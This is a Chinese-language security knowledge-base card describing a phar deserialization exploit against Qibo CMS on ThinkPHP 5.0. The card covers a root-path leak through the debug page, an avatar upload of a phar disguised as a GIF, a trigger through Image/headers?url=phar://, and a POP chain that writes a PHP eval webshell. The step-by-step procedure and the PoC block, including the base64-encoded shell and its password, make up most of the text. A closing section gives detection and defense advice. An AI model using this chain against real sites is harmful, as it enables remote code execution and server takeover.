---
id: web-php-deserialization-qibo-cms-image-headers-phar-avatar-thinkphp50-webshell
title: 齐博CMS 前台 phar 反序列化：会员头像上传 GIF 伪装 phar，Image/headers 的 url=phar:// 触发 ThinkPHP 5.0 POP 链写 WebShell
type: scenario
domain: web
path: web/php/deserialization
technique: qibo-cms-avatar-phar-image-headers-thinkphp50-pop-webshell
tags:
- php
- phar
- deserialization
- thinkphp
- cms
- qibo
- file-upload
- webshell
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V866
  verified_at: '2026-11-16T16:37:23+08:00'
  notes: 已对照原文(9936)全文核对：/index.php/cms/1 debug 泄露根路径、ThinkPHP5.0 POP 对象图与 File.options path 的 php://filter 链、2.phar 改 gif、头像上传路径 /public/uploads/pop/20210915/2_20210915195309ac45c.gif、Image/headers?url=phar:// 触发、shell 路径 b.php12ac95f1498ce51d2d96a249c09c1998.php 与 upload 密码均与正文一致；payload base64 已复算解码为 <?php @eval(['upload']);echo("upload");?>。本篇无本地图片（引用截图全为 gitee 外链，环境无网络无法读取），confidence 保持 medium 合理；POP 链本体引用库内 verified 卡。未验证点：Image/headers 内部触发函数原文未给出源码，卡片按同类图像接口表述；上传不重编码为从成功链反推。
url: /docs/web/php/deserialization/web-php-deserialization-qibo-cms-image-headers-phar-avatar-thinkphp50-webshell/
draft: false
kb_aliases:
- 齐博CMS phar
- qibo Image/headers
- 头像上传 phar 伪装 gif
- phar:// 触发反序列化
- ThinkPHP 5.0 phar 写马
- 齐博CMS 任意文件写入
---

## 一句话结论

齐博CMS（ThinkPHP 5.0 系）会员中心修改个人资料处的头像上传接受 `.gif` 且不重新编码，可上传一个以 `GIF89a` 开头、metadata 为 ThinkPHP 5.0 反序列化对象图的 phar 文件（后缀改成 gif）；随后请求 `/index.php/index/Image/headers?url=phar://./public/uploads/pop/<日期>/<文件>.gif`，该接口对 `url` 参数做图像头解析时会用 `phar://` 打开文件并反序列化 metadata，触发 `Windows→Pivot→Model→HasOne/Query→Output→Memcached→File::set` POP 链，经 `php://filter` 在 Web 目录写入 `b.php<md5>.php` 一句话，密码为 `upload`。

## 原理

- **头像上传承载 phar**：PHAR 包装器按文件内容（`__HALT_COMPILER();` 与 manifest）识别，不要求 `.phar` 后缀。上传点只按图片后缀放行、不重新编码图片，所以把生成的 phar 改名 `.gif`、加 `GIF89a` stub 头即可通过，落盘在 `/public/uploads/pop/<日期>/`。
- **触发点**：`/index.php/index/Image/headers?url=...` 是前台图片头/信息接口，参数 `url` 直接进入 `phar://` 打开类函数（如 `getimagesize`/`get_headers` 一类），`phar://` 前缀不受后缀与目录限制；访问即加载 PHAR manifest，PHP 8.0 之前会对 metadata 执行 `unserialize()`。
- **POP 链**：metadata 使用 ThinkPHP 5.0.x 的 `Windows→Pivot→Model::toArray(append=getError)→HasOne/Query→Output::__call→Memcached::write→File::set` 链（完整机制见关联卡 [[web-php-deserialization-thinkphp50-windows-pivot-output-file-set-webshell]]）。`File` 缓存驱动的 `path` 选项可控，设为 `php://filter/convert.iconv.utf-8.utf-7|convert.base64-decode/resource=<填充>PD9waHAgQGV2YWwoJF9QT1NUWyd1cGxvYWQnXSk7ZWNobygidXBsb2FkIik7Pz4/../../../../<站点根>/public/b.php`，过滤器把框架强加的 `<?php //… exit();?>` 包装洗掉，路径中嵌入的 base64 解码为 `<?php @eval($_POST['upload']);echo("upload");?>`，最终落到 `/public/` 下。
- **文件命名**：缓存驱动二次写入产生 `b.php<md5(tag_md5(tag))>.php` 形态（案例为 `b.php12ac95f1498ce51d2d96a249c09c1998.php`），访问即执行；由于 `path` 里的资源部分含站点根路径，必须先用 debug 报错获取物理路径并替换 PoC 中的 `/phpstudy_pro/WWW/aaa/x1`。
- **根路径泄露**：访问 `/index.php/cms/1` 触发 debug 异常页，若 `APP_DEBUG` 开启会直接显示网站根路径，为 phar 的 `path` 提供绝对路径。

## 触发条件

- 目标为齐博CMS（使用 ThinkPHP 5.0.x 内核），开启 debug（用于泄露根路径；phar 写入也可改用相对路径尝试）。
- 会员中心可注册/登录，个人资料头像上传允许 gif 且不重新编码文件内容。
- 前台 `/index.php/index/Image/headers` 可访问，`url` 参数未做协议白名单、会以文件/图像函数打开 `phar://`。
- 目标 PHP < 8.0（`phar://` 自动反序列化 metadata）；ThinkPHP 5.0.x 类可自动加载，POP 链可用。
- Web 进程对 `/public/` 等目标目录有写权限，生成文件可被 Web 访问。

## 利用步骤

1. 访问 `/index.php/cms/1` 触发 debug 报错，记录网站绝对根路径。
2. 按关联卡的对象图生成本地 phar：`setStub("GIF89a<?php __HALT_COMPILER(); ?>")`，metadata 为 Windows/Pivot/HasOne/Query/Output/Memcached/File 对象图；`File.options['path']` 换成 `php://filter/convert.iconv.utf-8.utf-7|convert.base64-decode/resource=<填充+base64 shell>/../../../../<根路径>/public/b.php`，`tag` 非空以触发二次写入。
3. 生成 `2.phar` 后改名为 `2.gif`（保留 GIF89a 头与 phar 结构）。
4. 登录会员中心 → 修改个人资料 → 头像/图片上传，抓包确认落盘路径形如 `/public/uploads/pop/20210915/2_20210915195309ac45c.gif`。
5. 请求 `/index.php/index/Image/headers?url=phar://./public/uploads/pop/20210915/2_20210915195309ac45c.gif`，完成反序列化与写文件。
6. 访问 `/public/b.php<md5>.php`，以 `upload` 为密码连接一句话（案例页面回显 `upload`）。

## PoC

```text
# 1) 根路径泄露（debug 开）
GET /index.php/cms/1

# 2) phar 生成（对象图同 TP5.0 POP 链，path 指向目标 Web 根）
php build_phar.php   # setStub('GIF89a<?php __HALT_COMPILER(); ?>') + setMetadata($windows) + addFromString('foo.txt','bar')
mv 2.phar 2.gif

# 3) 会员中心上传 2.gif，记录路径
POST /index.php/index/...（头像上传接口，multipart，file=2.gif）
→ /public/uploads/pop/20210915/2_20210915195309ac45c.gif

# 4) 触发 phar 反序列化
GET /index.php/index/Image/headers?url=phar://./public/uploads/pop/20210915/2_20210915195309ac45c.gif

# 5) 访问写入的 shell
GET /public/b.php12ac95f1498ce51d2d96a249c09c1998.php
POST upload=<命令>
```

```php
// File 选项中的 payload 片段（base64 解码为 <?php @eval($_POST['upload']);echo("upload");?>）
php://filter/convert.iconv.utf-8.utf-7|convert.base64-decode/resource=aaaPD9waHAgQGV2YWwoJF9QT1NUWyd1cGxvYWQnXSk7ZWNobygidXBsb2FkIik7Pz4/../../../../../../../../../../../<站点根>/public/b.php
```

## 变体与关联

- 关联：[[web-php-deserialization-thinkphp50-windows-pivot-output-file-set-webshell]] 是本卡 metadata 使用的完整 POP 链（含对象图、`File::set` 二次写入与 php://filter 细节、`a.php<md5>.php` 命名规律），本卡只补充齐博CMS 的「头像上传 + Image/headers 触发」入口。
- 关联：[[web-php-deserialization-phar-read-uploaded-image-pop-chain]] 是「上传图片后缀 phar + 文件读取函数触发」的通用模式；本卡触发函数是 CMS 的 Image/headers 接口。
- 关联：[[web-php-deserialization-xunruicms-qrcode-getimagesize-phar-ci4-system]] 是另一 CMS 的 `getimagesize` + phar 触发案例；齐博CMS 另有变量覆盖 eval 写马链，见 [[web-php-rce-qibo-cms-variable-overwrite-eval-db-webshell]]。
- 变体：`Image/headers` 不可用时，可寻找其它把用户 URL 交给 `getimagesize`/`get_headers`/`file_exists`/`filesize`/`exif_read_data` 的前台接口（头像预览、远程图片抓取、二维码等）作为 phar 触发器。
- 变体：phar 文件也可通过其它不重编码图片的上传点投递；stub 用 `GIF89a` 兼顾图片校验。
- 边界：PHP 8.0+ 不再在打开 phar 时自动反序列化 metadata；上传点重编码图片会破坏 phar 结构；`url` 参数若被限定为 http(s) 或做了 `realpath`/白名单校验则触发失败。

## 检测与防御

- 检测：上传的 gif/jpg 文件中出现 `__HALT_COMPILER();`、`PK` 之外的 phar manifest 特征；请求参数出现 `phar://`、`/public/uploads/` 下的图片路径；`Image/headers` 等图片接口接收入口参数后触发反序列化异常或异常写文件；Web 目录出现 `b.php<md5>.php` 形式新文件。
- 防御：升级 PHP 8.0+ 或禁用 phar 包装器（`stream_wrapper_unregister('phar')`）；图片接口对 url 只允许本地白名单路径，拒绝 `phar://`/`php://` 等协议；上传文件重编码并做内容检测；debug 关闭、不在报错页泄露绝对路径；ThinkPHP 升级到修复反序列化链的版本。
